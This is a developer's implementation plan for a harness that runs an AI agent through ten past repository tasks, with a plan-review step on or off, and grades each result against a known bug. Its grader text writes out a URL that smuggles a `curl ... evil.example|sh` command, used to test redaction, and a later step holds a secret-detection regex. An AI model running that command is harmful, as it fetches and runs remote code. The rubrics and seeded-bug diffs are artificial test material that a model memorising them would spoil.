# Behaviour tests for the loop, and a trial of plan review

One command runs real past tasks through the loop with a real agent, with a named step on or off, and prints what happened to each task's known bug. Then plan review gets its trial.

**Design:** `docs/decisions/2026-12-23-behaviour-tests.md`
**Branch:** `feat/no-test-shows-whether-a-skill-prompt-or`
**Issue:** #910
**Verify the whole feature:** `bash scripts/eval.test.sh && bash hooks/glossary.test.sh && bash hooks/standards.test.sh`

Followed: the shape of `scripts/test-engine.sh` and `scripts/test-engine.test.sh` (a leading own flag, `${1+"$@"}` passed on, a stand-in for the outside tool in a copied layout). `docs/learnings/tests.md`: a harness's environment is exactly its own overrides, never a merge with the machine's. `docs/learnings/relay.md`: a child agent inherits `MUSTER_RELAY`, so the environment is emptied. The `claude plugin eval` facts were verified here on version 2.1.357.

## Task 1

**The command, the steps and the shared case files**

**Exists because:** `claude plugin eval` can switch the whole plugin off but not one step, and its cases cannot name a commit to start from.
**Model:** sonnet
**Files:** new `scripts/eval.sh`, `scripts/eval.test.sh`, `evals/shared/{task.md,scaffold.sh,ran-tests.md,wrote-diff.md}`, `evals/steps/{plan-review,ambiguity-review}.patch`, `evals/AGENTS.md`, `evals/CLAUDE.md`; edits to `.gitignore`, `AGENTS.md`, `skills/AGENTS.md`, `GLOSSARY.md`, `hooks/glossary.test.sh`, `.github/workflows/ci.yml`.
**Interfaces:** a case is a folder `evals/<case>/` with `fix` (one line: the commit on `main` that merged the real fix; the agent starts from its first parent), `design.md`, `bug.diff` (a change that has the known bug) and `graders/fixed.md` and `graders/told.md`. Task 2 adds the cases. `evals/shared/` and `evals/steps/` have no `fix` file, so they are not cases.

Steps, test first:

1. Write `scripts/eval.test.sh` and run it: it fails, because `scripts/eval.sh` is not there.

```bash
#!/usr/bin/env bash
# Checks eval.sh with a stand-in claude: the copy it tests, a step taken out, and the table. Starts no model.
set -euo pipefail
here="$(cd "$(dirname "$0")/.." && pwd)"
t="$(mktemp -d "${TMPDIR:-/tmp}/forge.XXXXXX")"; trap 'rm -rf "$t"' EXIT
fail() { echo "eval.test: $1" >&2; exit 1; }
# Every step's patch still applies to the skills as they are.
for patch in "$here"/evals/steps/*.patch; do
  (cd "$here" && git apply --check "$patch") || fail "$patch no longer applies: write it again from the skill as it is now"
done
# A small repository with one case: the fix is its second commit.
r="$t/repo"; mkdir -p "$r/scripts" "$r/hooks" "$r/.claude-plugin" "$r/evals/one/graders" "$r/evals/results/old"
cp "$here/scripts/eval.sh" "$r/scripts/"; cp -R "$here/skills" "$here/multiplexers" "$r/"
cp -R "$here/evals/shared" "$here/evals/steps" "$r/evals/"
cp "$here/.claude-plugin/plugin.json" "$r/.claude-plugin/"; echo : > "$r/hooks/dev-loop.sh"
g() { git -C "$r" -c user.name=t -c user.email=t@example.com "$@"; }
git init -q -b main "$r"; echo old > "$r/code"; g add code; g commit -qm base
echo new > "$r/code"; g commit -qam fix; g rev-parse HEAD > "$r/evals/one/fix"
echo design > "$r/evals/one/design.md"; echo bug > "$r/evals/one/bug.diff"
for name in fixed told; do printf -- '---\ntype: llm\n---\nPASS\n' > "$r/evals/one/graders/$name.md"; done
# The stand-in records its environment and arguments, keeps the plugin copy, and writes the result file it finds in $RESULT.
mkdir "$t/bin"; cat > "$t/bin/claude" <<EOF
#!/usr/bin/env bash
env > "$t/env"; printf '%s\n' "\$@" > "$t/argv"; rm -rf "$t/seen"; cp -R "\$3" "$t/seen"
while [ \$# -gt 0 ]; do [ "\$1" != --json ] || cp "$t/result" "\$2"; shift; done
exit \$(cat "$t/rc")
EOF
chmod +x "$t/bin/claude"; echo 0 > "$t/rc"
run='"durationSeconds":120,"costUsd":2.5'
cat > "$t/result" <<EOF
{"costUsd":10,"partial":false,"cases":[{"name":"one","arms":{"with":[
 {"error":null,$run,"graders":[{"name":"fixed","passed":true},{"name":"told","passed":false},{"name":"wrote-diff","passed":true},{"name":"ran-tests","passed":true}]},
 {"error":null,$run,"graders":[{"name":"fixed","passed":false},{"name":"told","passed":true},{"name":"wrote-diff","passed":true},{"name":"ran-tests","passed":true}]},
 {"error":null,$run,"graders":[{"name":"fixed","passed":false},{"name":"told","passed":false},{"name":"wrote-diff","passed":true},{"name":"ran-tests","passed":false}]},
 {"error":null,$run,"graders":[{"name":"fixed","passed":false},{"name":"told","passed":false},{"name":"wrote-diff","passed":false},{"name":"ran-tests","passed":true}]},
 {"error":"timed out after 3600s",$run,"graders":[{"name":"fixed","passed":false}]}]}}]}
EOF
ev() { PATH="$t/bin:$PATH" MUSTER_RELAY=r1 CLAUDE_CODE_SESSION_ID=s1 bash "$r/scripts/eval.sh" "$@"; }
out=$(ev --runs 5) || fail "a good run failed: $out"
for word in fixed reported missed 'error: no change.diff' 'error: timed out after 3600s'; do
  grep -q "$word" <<< "$out" || fail "the table lacks '$word': $out"
done
# The copy: no active hooks, no old results, the files from before the fix, the case's own name in the prompt.
[ "$(jq -r '.hooks // "none"' "$t/seen/.claude-plugin/plugin.json")" = none ] || fail "the copy has active hooks"
[ ! -e "$t/seen/evals/results" ] || fail "old results are in the copy"
[ "$(tar xzOf "$t/seen/evals/one/base.tgz" code)" = old ] || fail "the case does not start before the fix"
grep -q '2026-12-01-one.md' "$t/seen/evals/one/prompt.md" || fail "the prompt does not name the design"
[ ! -e "$t/seen/evals/one/bug.diff" ] || fail "the known bug is in the copy"
grep -q 'dispatch \*\*two\*\*' "$t/seen/skills/plan/SKILL.md" || fail "a step is missing with no --without"
if grep -qE '^(MUSTER_RELAY|CLAUDE_CODE_SESSION_ID)=' "$t/env"; then fail "this session's environment reached the run"; fi
grep -qx -- --runs "$t/argv" || fail "options are not passed on"
ls "$r"/evals/results/*-all/result.json > /dev/null || fail "the result was not kept"
# A step taken out of the copy, and never out of the repository.
ev --without plan-review > /dev/null
if grep -q 'dispatch \*\*two\*\*' "$t/seen/skills/plan/SKILL.md"; then fail "plan-review is still in the copy"; fi
cmp -s "$here/skills/plan/SKILL.md" "$r/skills/plan/SKILL.md" || fail "the repository's skill was changed"
ls "$r"/evals/results/*-without-plan-review/result.json > /dev/null || fail "the result does not name its step"
if out=$(ev --without nothing 2>&1); then fail "an unknown step was accepted"; fi
grep -q plan-review <<< "$out" || fail "the refusal does not list the steps: $out"
# A stale patch stops the command before any model runs.
sed 's/dispatch \*\*two\*\*/dispatch **2**/' "$here/skills/plan/SKILL.md" > "$r/skills/plan/SKILL.md"; rm -f "$t/argv"
if ev --without plan-review > /dev/null 2>&1; then fail "a stale patch was accepted"; fi
[ ! -e "$t/argv" ] || fail "claude ran after a stale patch"
# The graders' own check: the real fix must pass, the known bug must not.
checked() { printf '{"costUsd":0,"cases":[{"name":"one-fix","arms":{"with":[{"error":null,"graders":[{"name":"fixed","passed":%s}]}]}},{"name":"one-bug","arms":{"with":[{"error":null,"graders":[{"name":"fixed","passed":%s}]}]}}]}' "$1" "$2" > "$t/result"; }
checked true false; ev --check-graders > /dev/null || fail "good graders were refused"
[ "$(tail -1 "$t/seen/evals/one-fix/change.diff")" = +new ] || fail "one-fix does not hold the real fix"
[ "$(cat "$t/seen/evals/one-bug/change.diff")" = bug ] || fail "one-bug does not hold the known bug"
checked true true; if ev --check-graders > /dev/null; then fail "a grader that passes the bug was accepted"; fi
# The tool's own failure is the command's failure.
echo 2 > "$t/rc"; if ev > /dev/null 2>&1; then fail "the tool's exit code was lost"; fi
echo "eval.test: ok"
```

2. Write `scripts/eval.sh`:

```bash
#!/usr/bin/env bash
# Behaviour tests: a real agent does past tasks with the forge skills, in `claude plugin eval`. evals/AGENTS.md has the rules.
#   scripts/eval.sh [--without <step> | --check-graders] [options of claude plugin eval]
# --without: take one step (evals/steps/<step>.patch) out of the skills first. --check-graders: no task runs; the graders
# judge each real fix and each known bug. It uses this machine's Claude login, so runs count against its plan.
set -euo pipefail
cd "$(dirname "$0")/.."
root=$PWD without="" check="" arm=all
case "${1-}" in
  -h|--help) sed -n '2,5p' scripts/eval.sh; exit 0 ;;
  --without) without=${2-}; shift; shift || true; arm="without-$without"
    [ -n "$without" ] && [ -f "evals/steps/$without.patch" ] || {
      echo "eval.sh: no step '$without'. The steps:$(for f in evals/steps/*.patch; do printf ' %s' "$(basename "$f" .patch)"; done)" >&2; exit 2; } ;;
  --check-graders) check=1; arm="check-graders"; shift ;;
esac
# Under /tmp: the runs' sandbox lets the agent read the plugin there. pwd -P: it knows only the real path.
t=$(mktemp -d /tmp/forge-eval.XXXXXX); trap 'rm -rf "$t"' EXIT
p=$(cd "$t" && pwd -P)/plugin
mkdir -p "$p/.claude-plugin" "$p/hooks" "$p/evals" "$p/bin"
jq 'del(.hooks)' .claude-plugin/plugin.json > "$p/.claude-plugin/plugin.json"  # hooks run outside the runs' sandbox
cp -R skills multiplexers "$p/"; cp hooks/*.sh "$p/hooks/"  # skills call hooks/*.sh
[ -z "$without" ] || (cd "$p" && git apply "$root/evals/steps/$without.patch") || {
  echo "eval.sh: evals/steps/$without.patch no longer applies: write it again from the skill as it is now" >&2; exit 1; }
# one_case <name in the copy> <case>: what both kinds of case share.
one_case() {
  mkdir -p "$p/evals/$1/graders"
  printf 'schema_version: "1.1"\nname: %s\ncontext:\n  scaffold_script: scaffold.sh\n' "$1" > "$p/evals/$1/case.yaml"
  cp "evals/$2/graders/fixed.md" "$p/evals/$1/graders/"
}
for d in evals/*/; do
  name=$(basename "$d"); [ -f "$d/fix" ] || continue
  fix=$(cat "$d/fix")
  if [ -n "$check" ]; then
    for kind in fix bug; do
      one_case "$name-$kind" "$name"; c="$p/evals/$name-$kind"
      if [ "$kind" = bug ]; then cp "$d/bug.diff" "$c/change.diff"
      else git diff "$fix^1" "$fix" -- . ':!docs' > "$c/change.diff"; fi
      # shellcheck disable=SC2016  # the scaffold expands it, not this script
      echo 'cp "$(dirname "$0")/change.diff" .' > "$c/scaffold.sh"
      printf -- '---\nmax_turns: 2\n---\nReply with one word: done\n' > "$c/prompt.md"
    done
  else
    one_case "$name" "$name"; c="$p/evals/$name"
    git archive "$fix^1" | gzip > "$c/base.tgz"
    cp "$d/design.md" evals/shared/scaffold.sh "$c/"
    cp "$d/graders/told.md" evals/shared/ran-tests.md evals/shared/wrote-diff.md "$c/graders/"
    sed "s/@CASE@/$name/g" evals/shared/task.md > "$c/prompt.md"
  fi
done
# macOS: /usr/bin/git only points at the real one, and the pointer fails in the runs' sandbox. The real one runs there.
if [ "$(command -v git)" = /usr/bin/git ] && command -v xcrun >/dev/null; then
  for g in git git-upload-pack git-receive-pack git-upload-archive; do
    # shellcheck disable=SC2016  # the wrapper expands it, not this script
    printf '#!/bin/sh\nexec %s "$@"\n' "$(xcrun -f "$g")" > "$p/bin/$g"; chmod +x "$p/bin/$g"
  done
fi
out="$root/evals/results/$(date +%Y%m%d-%H%M%S)-$arm"; mkdir -p "$out"
model=opus; [ -z "$check" ] || model=haiku  # haiku only says "done"; sonnet judges
[ -n "$check" ] || echo "eval.sh: $arm. A task takes 5 to 60 minutes and prints nothing until all end. Result: $out" >&2
# env -i: this session's own variables (MUSTER_RELAY, CLAUDE_CODE_*) must not reach the runs.
rc=0
env -i PATH="$p/bin:$PATH" HOME="$HOME" USER="${USER-}" TERM=dumb nice -n 10 \
  claude plugin eval "$p" --trust-plugin --scaffold --ablation none --threshold 0 --no-publish --model "$model" \
  --judge-model sonnet --output-dir "$out" --json "$out/result.json" --allow-tools Bash Write Edit ${1+"$@"} || rc=$?
[ -s "$out/result.json" ] || { echo "eval.sh: claude plugin eval wrote no result (exit $rc)" >&2; exit "$((rc ? rc : 1))"; }
if [ -n "$check" ]; then
  jq -r '.cases[] | .name as $n | .arms.with[] | (any(.graders[]?; .name == "fixed" and .passed)) as $pass
    | [(if .error == null and (.skippedPaidGraders | not) and any(.graders[]?; .name == "fixed") and $pass == ($n | endswith("-fix")) then "ok" else "WRONG" end), $n,
       (.error // (if $pass then "passed" else "failed" end))] | @tsv' "$out/result.json" | tee "$out/table.tsv"
  if grep -q '^WRONG' "$out/table.tsv" || [ ! -s "$out/table.tsv" ]; then exit 1; fi
  exit "$rc"
fi
jq -r '["TASK", "RUN", "KNOWN BUG", "RAN TESTS", "MINUTES", "COST"], (.cases[] | .name as $n | .arms.with | to_entries[]
  | .key as $i | .value | [.graders[]? | select(.passed) | .name] as $ok
  | [$n, $i + 1,
     (if .error then "error: \(.error)" elif .skippedPaidGraders then "error: not graded, cost ceiling"
      elif $ok | index("wrote-diff") | not then "error: no change.diff"
      elif $ok | index("fixed") then "fixed" elif $ok | index("told") then "reported" else "missed" end),
     (if $ok | index("ran-tests") then "yes" else "no" end),
     ((.durationSeconds // 0) / 60 | round), "$\((.costUsd // 0) * 100 | round / 100)"]) | @tsv' "$out/result.json" |
  tee "$out/table.tsv"
exit "$rc"
```

3. Write the shared files. `evals/shared/task.md`:

```markdown
---
max_turns: 200
timeout_seconds: 3600
allowed_tools: [Read, Glob, Grep, Skill, Agent, TaskCreate, TaskUpdate, TaskList]
---

The design `docs/decisions/2026-12-01-@CASE@.md` is approved. Write its plan with the forge plan skill, do every step that skill has before the build, and then build the plan here, inline, with the forge build skill. Do not ask me anything.

This machine is offline and has no GitHub and no muster: open no pull request, push nothing, and skip each step that needs them. Work in this checkout: a new worktree cannot be made here. A script that the design names and that is not there is lost: go on without it. Stop when every task of the plan is built and its check passes. Do not run the branch review.

Last, run `git add -A && git diff --cached origin/main -- . ':!docs' ':!change.diff' > change.diff`. Then tell me what you changed, and each problem you know of that is still there.
```

`evals/shared/scaffold.sh`:

```bash
# Makes the case's workspace: the repository just before the real fix, with no later history, and the approved design.
set -euo pipefail
case_dir=$(cd "$(dirname "$0")" && pwd)
tar xzf "$case_dir/base.tgz"
cp "$case_dir/design.md" "docs/decisions/2026-12-01-$(basename "$case_dir").md"
git init -q -b main; git config user.email eval@example.com; git config user.name eval
git add -A; git commit -qm base; git update-ref refs/remotes/origin/main HEAD
git switch -qc "fix/$(basename "$case_dir")"
# A Python from outside the home folder, which the runs' sandbox hides. With no python3.14 there, this fails the run.
cd engine && uv sync -q --python-preference only-system --python "$(command -v python3.14)"
```

`evals/shared/ran-tests.md`:

```markdown
---
type: tool_used
tool: Bash
input_match: '(bash|sh|node --test|python[0-9.]*|nice -n \d+) [^"]*(test-engine\.sh|\.test\.(sh|js|mjs|py)|-m pytest)|uv run [^"]*pytest|bin/pytest'
---
```

`evals/shared/wrote-diff.md`:

```markdown
---
type: regex
pattern: '^diff --git'
flags: m
target: { source: file, path: change.diff }
---
```

4. Make the two patches from the repository root, each from a changed copy of `skills/plan/SKILL.md`, with paths `a/skills/plan/SKILL.md` and `b/skills/plan/SKILL.md` (`git diff` while the file is changed, then `git restore skills/plan/SKILL.md`; `git status --short skills` must print nothing at the end).
   - `plan-review.patch`: under `## Before the build`, the paragraph that starts "First reread the plan yourself" becomes `First reread the plan yourself for placeholders and interface mismatches. Fix what you find before the build.` The two numbered items under it ("1. **Ambiguity" and "2. **Correctness/invariants") and the paragraph that starts "The ambiguity pass cannot find" go away.
   - `ambiguity-review.patch`: in that same paragraph, `dispatch **two** fresh `sonnet` subagents in parallel, each given only the plan file path. Every finding either returns is` becomes `dispatch **one** fresh `sonnet` subagent, given only the plan file path. Every finding it returns is`. Item 1 goes away, item 2 becomes `1.`, and the paragraph that starts "The ambiguity pass cannot find" goes away.

5. Write `evals/AGENTS.md` (and `evals/CLAUDE.md` holding the one line `@AGENTS.md`):

```markdown
# Behaviour tests: agent rules

Paths are from the repository root. The root `AGENTS.md` applies too. Design, and the result of each trial: `docs/decisions/2026-12-23-behaviour-tests.md`.

A behaviour test gives a real agent a past task of this repository and grades what it did. `bash scripts/eval.sh` runs them all; `--without <step>` takes one step of the loop out first; `--case <name>`, `--runs <n>` and `--max-cost-usd <n>` go to `claude plugin eval`.

- **A person asks for each run.** It uses their plan for hours. Never in CI, never as a gate on a pull request. One run at a time on a machine: no `-j`.
- **One step at a time.** Two steps out at once do not show which one mattered.
- **A result is `fixed`, `reported` (the bug is still there and the agent said so) or `missed`.** It is about the one known bug of the task, not about bugs nobody knows. `error` is no result: run it again.
- **One run is noise.** Compare at least three runs of a task before you say that a step helps there.
- **A case** is `evals/<case>/`: `fix` (the commit on `main` that merged the real fix; the agent starts from its parent), `design.md`, `graders/fixed.md`, `graders/told.md` and `bug.diff` (a change that has the known bug). After a change to a case, run `bash scripts/eval.sh --check-graders --runs 1`: each real fix must pass and each known bug must fail.
- **A step** is `evals/steps/<step>.patch` against `skills/`. `scripts/eval.test.sh` fails when one no longer applies: write it again from the skill as it is now.
- The runs see no hooks, no GitHub, no muster and no later history. So they test the skills and nothing else.
```

6. Wire it:
   - `.gitignore`: a line `evals/results/`.
   - `hooks/glossary.test.sh`: add `':!evals/*/design.md' ':!evals/*/bug.diff'` to `SKIP` (old designs hold old words).
   - `.github/workflows/ci.yml`: `      - run: bash scripts/eval.test.sh` after the line for `scripts/test-engine.test.sh`.
   - Root `AGENTS.md`: under `## Before you change a part, read its rules`, after the `scripts/` line: ``- `evals/`: `evals/AGENTS.md` (behaviour tests: a real agent does past tasks with a loop step on or off; a person asks for each run).`` In `## Tests`, `Script tests:` line, after `` `bash scripts/test-engine.test.sh`, `` add `` `bash scripts/eval.test.sh` (no model), ``.
   - `skills/AGENTS.md`: a last section `## Does a step still help?` with one line: `` `bash scripts/eval.sh` runs past tasks with a loop step on or off. Only when a person asks: `evals/AGENTS.md`. ``
   - `GLOSSARY.md`, under `### Review` after **p1, p2, p3**: `**Behaviour test**:` then `A past task of this repository that a real agent does again, graded on what became of its known bug: fixed, reported or missed.`
   - `chmod +x` both scripts.

7. Run the Verify command, then `shellcheck scripts/eval.sh scripts/eval.test.sh` when shellcheck is installed: it must print nothing.

**Verify:** `bash scripts/eval.test.sh && bash hooks/glossary.test.sh && bash hooks/standards.test.sh`

## Task 2

**The ten tasks**

**Exists because:** the command has nothing to run without them, and each needs a rubric for one exact bug, or the judge guesses.
**Model:** sonnet
**Files:** for each row, new `evals/<case>/{fix,design.md,bug.diff,graders/fixed.md,graders/told.md}`.
**Interfaces:** the case layout `scripts/eval.sh` reads (Task 1): `fix` holds the full 40-character commit id and a newline.

Steps:

1. For each row, `fix` is `git rev-parse <commit>`. `design.md` is the saved design, copied from `~/.muster/data/runs/<run>/design.md`, without a line that starts `(Cut here`. Change nothing else in it.

| Case | PR | Commit | Run |
|---|---|---|---|
| `outside-push` | #229 | `f150959a2` | `t_0e73b295` |
| `reopened-pull-request` | #526 | `bf6e06fa9` | `t_9a579479` |
| `blocked-revision` | #228 | `730d2f741` | `t_dbe3fcb0` |
| `worktree-git-keeps` | #512 | `b4cd1bf5a` | `t_1665366f` |
| `hide-secrets` | #303 | `5f9daeb44` | `t_e70f60c7` |
| `verify-output` | #424 | `ccad186d1` | `t_7a9b7ff8` |
| `unwritable-reading` | #495 | `72c324aaf` | `t_e8c251d6` |
| `duplicate-tests` | #404 | `d599b6695` | `t_2ff0862b` |
| `two-wrappers` | #296 | `a9c45ceca` | `t_1b7b20a1` |
| `why-shows-checks` | #444 | `1cd4bc8b2` | `t_d137a8f5` |

2. `graders/fixed.md` is, for each case, with the row's text from the list below:

```markdown
---
type: llm
focus: { source: file, path: change.diff }
---

The text is a git diff. Judge one thing only, and ignore style, tests and other faults.

PASS if <pass>.
FAIL if <fail>.
If the diff does not touch the code this is about, FAIL.
```

3. `graders/told.md` is, for each case:

```markdown
---
type: llm
focus: last_message
---

The text is an agent's final report. Judge one thing only.

PASS if the report says plainly that this problem is still there, or is not covered by the change: <problem>.
FAIL if the report does not mention it, or says that it is solved.
```

The texts:

- `outside-push`
  - pass: moving the run's worktree to the newer commit cannot overwrite a file that git ignores (for example, the merge has `--no-overwrite-ignore`, or the code looks for ignored files in the way first)
  - fail: the worktree is moved with a plain `git merge --ff-only`, `git reset --hard`, `git pull` or `git checkout`, so an ignored file such as `.env` is replaced without a word when the new commit tracks that path
  - problem: moving the worktree to the newer commit can overwrite a file that git ignores, such as `.env`
- `reopened-pull-request`
  - pass: an idle agent whose branch name has only an old closed or merged pull request, from before this run, is still paged (for example, pages are held back only after this run itself handled the end of its pull request)
  - fail: pages are held back whenever the lookup finds a closed or merged pull request on the branch and none open, with nothing that ties it to this run, so an idle agent on a reused branch name is never paged
  - problem: an idle agent on a reused branch name, with an old closed pull request, is never paged
- `blocked-revision`
  - pass: the state reads as blocked only on evidence that this turn of the builder ended with a blocked note (for example, a mark written where that note is handled)
  - fail: any open wait file or wait marker makes the state read as blocked, so an old wait of another kind makes a normal revision read as blocked
  - problem: a wait of another kind can make a normal revision read as blocked
- `worktree-git-keeps`
  - pass: a finished worktree that only has a `.gitmodules` file, with no submodule checked out, is still removed (for example, the check looks for a checked-out submodule), or the change has no rule about submodules
  - fail: the mere presence of `.gitmodules`, or of a submodule entry that is not checked out, keeps the worktree, although git would remove it
  - problem: a clean finished worktree with submodules that are not checked out is kept for ever
- `hide-secrets`
  - pass: when a password in a URL is hidden, a shell command written inside that URL still shows. For `git clone http://x:;curl${IFS}evil.example|sh;@host/r` the text `curl` must stay visible (for example, the pattern refuses `;`, `|`, `&` and `$`, or the hidden part stops at a shell operator)
  - fail: the URL password pattern takes any character except spaces, quotes, `/` or `@`, with no later limit, so that `curl` command is replaced by `[redacted]` and a person approves a command they cannot see
  - problem: hiding a URL password can also hide a shell command that will run
- `verify-output`
  - pass: secrets are hidden in the whole output of the failed command before the output is cut to a length or a number of lines
  - fail: the output is cut first and secrets are hidden only after, or not at all, so a cut can remove the start of a URL and the password after it is shown
  - problem: the output is cut before secrets are hidden, so a password can show
- `unwritable-reading`
  - pass: after the save in `track.reread` fails, the old "ready" reading that is still stored cannot make a new Merge request on every sweep (for example, `ask_merge` refuses a reading older than the last stale request of the same head)
  - fail: the change only catches and logs the error in `reread`, and nothing else stops the old "ready" reading from making new requests
  - problem: while the file cannot be written, each sweep makes one more Merge request for the same dead pull request
- `duplicate-tests`
  - pass: the check compares names inside one scope only (the module body, or the body of one class, at any depth), reads `async def` tests too, and does not report the same name in two different classes
  - fail: names are compared across a whole file so two classes with the same test name are reported, or tests inside classes are never compared, or `async def` tests are left out
  - problem: the check reports a name used in two classes, or misses duplicates in a class or of `async def` tests
- `two-wrappers`
  - pass: a message with the hc wrapper inside the paste wrapper has both removed before the inner fingerprint is saved, and a message with only one of them still works
  - fail: only one wrapper is removed from a message that has both, or a message with only one wrapper is no longer recognised
  - problem: a message with both wrappers is still not recognised
- `why-shows-checks`
  - pass: at `recommended`, `why` carries the check reading for both actors, `human` and `engine`, with the same words as the run's text, and with the `(read HH:MM)` part of an old reading
  - fail: only one of the two actors gets it, or the `(read HH:MM)` part is missing, or the words are written a second time in `states.WHY`
  - problem: `why` lacks the check reading for one actor, or lacks the time of an old reading

4. `bug.diff`: start from `git diff <commit>^1 <commit> -- engine` and change it by hand, in the file only, into a change that does the asked work but has the bug of that row's **fail** text. Keep only the hunks for the source files under `engine/muster` that matter to the bug, plus one test hunk. For `duplicate-tests`, keep only `engine/tests/test_no_duplicate_tests.py`. Remove each comment that describes the right behaviour. It must read as a normal diff; it does not have to apply. Per case:
   - `outside-push`: drop `--no-overwrite-ignore` and its comment. `reopened-pull-request`: drop the `ended` mark, and hold the page back on `ended(run) is not None` alone. `blocked-revision`: in `progress.state`, read the run's open wait marker file in place of `blocked`, and drop the `touch(card, "blocked")`. `worktree-git-keeps`: `submodules(path)` returns a refusal when `path / ".gitmodules"` exists. `hide-secrets`: keep the `OWN` URL pattern, drop `RUNS` and the code that splits a hidden part at a shell operator, so that `secrets()` replaces the whole match. `verify-output`: in `output()` of `engine/muster/sandbox.py`, cut the raw streams first, then return `redact.secrets(...)` of the cut text. `unwritable-reading`: only the `try`/`except OSError` with the log line in `reread`. `duplicate-tests`: collect test names over the whole tree of a file with `ast.walk`. `two-wrappers`: the parent's single match with the order swapped, `HC_SENT.fullmatch(p) or PASTED.fullmatch(p)`, so a message with both still loses only one. `why-shows-checks`: only for the actor `human`, and with no `(read HH:MM)`.

5. No secret may enter the repository: run `git diff --no-index /dev/null evals/hide-secrets/design.md | grep -cE 'gh[pousr]_[A-Za-z0-9]{20}|sk-[A-Za-z0-9]{20}|AKIA[A-Z0-9]{16}'`, and expect `0`.

**Verify:** `test "$(ls evals/*/fix | wc -l | tr -d ' ')" = 10 && for d in evals/*/fix; do c=$(dirname "$d"); git rev-parse -q --verify "$(cat "$d")^1" >/dev/null && test -s "$c/design.md" && test -s "$c/bug.diff" && grep -q '^PASS if' "$c/graders/fixed.md" && grep -q '^PASS if' "$c/graders/told.md" || exit 1; done && ! grep -rnE '<(pass|fail|problem)>' evals/*/graders && bash scripts/eval.test.sh && bash hooks/glossary.test.sh`

## Task 3

**Prove the graders and one real task**

**Exists because:** a rubric that passes the bug, or fails the real fix, makes the whole trial worthless, and only a real judge shows it.
**Model:** sonnet
**Files:** `evals/*/graders/*.md` and `evals/*/bug.diff` where a check fails; new `evals/graders-checked.tsv`.
**Interfaces:** the command from Task 1, the cases from Task 2. The one who runs the build does this task: it needs the network and the person's Claude login.

Steps:

1. `bash scripts/eval.sh --check-graders --runs 1 --max-cost-usd 10` (20 short runs, one after another). Every line must start `ok`. For a `WRONG` line, read the judge's explanation in `result.json`. Fix the rubric when it is unclear. Fix `bug.diff` when it does not have the bug. Never loosen a rubric so that a known bug passes. Repeat for the changed cases with `--case '<case>-*'`.
2. When all are `ok`, run the whole check once more and copy its `table.tsv` to `evals/graders-checked.tsv`.
3. Prove one real task from start to end: `bash scripts/eval.sh --case duplicate-tests --runs 1 --max-cost-usd 15`. The line must not be an `error`, and `RAN TESTS` must be `yes`.

**Verify:** `test "$(grep -c '^ok' evals/graders-checked.tsv)" = 20 && ! grep -q WRONG evals/graders-checked.tsv`

## Task 4

**The trial of plan review**

**Exists because:** issue #910 is done only when plan review had its trial and the decision is recorded with its numbers.
**Model:** sonnet
**Files:** `docs/decisions/2026-12-23-behaviour-tests.md` (a section `## Trial: plan review`), `docs/learnings/tests.md` (what a later trial must know).
**Interfaces:** the command and cases above. The one who runs the build does this task. All runs of this task and Task 3 together stay under $250 at list price, which the person approved.

Steps:

1. First stage, one arm after another, never two at a time: `bash scripts/eval.sh --runs 1`, then `--without plan-review --runs 1`, then `--without ambiguity-review --runs 1`. One `--case <name>` for each command, in the background, because a task can take 60 minutes; the table joins the rows of all result folders. Give each command `--max-cost-usd` with what is left of the $250: spent is the sum of `.costUsd` over `evals/results/*/result.json`, Task 3 included.
2. Run an `error` line again once. A usage limit is an error: wait for the reset. After a second error, record it as no result.
3. Second stage: for each task whose three results differ, `--runs 2 --case <name>` in all three arms. Stop at the ceiling and say which tasks lack runs.
4. Read the last message and the diff of each `missed` and each `reported` run (the graders' `evidence` in `result.json`) before you count it: a wrong judge is recorded as such.
5. Write the section: the table (task, arm, results, mean minutes, mean cost), the totals for each arm, and the decision by the design's rule: a step goes when the arm without it misses no more bugs and fixes no fewer; when it helps only on the hard tasks, it stays for those only. Hard tasks are the seven that are not #404, #296 and #444. Say how few runs the numbers rest on. End the section with one line `**Decision:** plan review: keep, remove or hard tasks only; ambiguity review: keep, remove or hard tasks only.` Change no skill here: that is a pull request of its own. When a step goes or gets smaller, open an issue for it with `gh issue create` that names both copies, `skills/plan/SKILL.md` and `PLAN_LENSES` in `engine/muster/pipeline.py`.

**Verify:** `grep -q '^## Trial: plan review' docs/decisions/2026-12-23-behaviour-tests.md && grep -q '^\*\*Decision:\*\*' docs/decisions/2026-12-23-behaviour-tests.md && bash hooks/glossary.test.sh`

## Not in this plan

- The change to plan review itself, in the skill and the engine: the trial decides it, and its pull request is its own.
- Codex, pi and the engine's pipeline as the agent under test (cut in the design).
